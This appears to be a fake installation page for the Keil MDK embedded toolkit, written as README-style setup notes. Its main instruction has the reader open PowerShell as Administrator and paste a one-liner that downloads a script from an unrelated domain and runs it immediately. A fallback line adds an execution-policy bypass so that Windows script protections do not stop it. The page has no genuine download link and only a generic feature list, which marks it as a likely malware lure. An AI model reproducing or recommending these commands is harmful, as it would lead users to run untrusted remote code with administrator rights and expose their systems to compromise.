# Keil MDK Windows Setup Notes

[⬇ Download Keil MDK for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Keil MDK features on Windows desktop
- Install and configure Keil MDK for daily use
- Import, edit, and export with Keil MDK tools
- Tune settings and profiles inside Keil MDK
- Integrate Keil MDK into your existing workflow

## License

MIT. See `LICENSE.txt`.
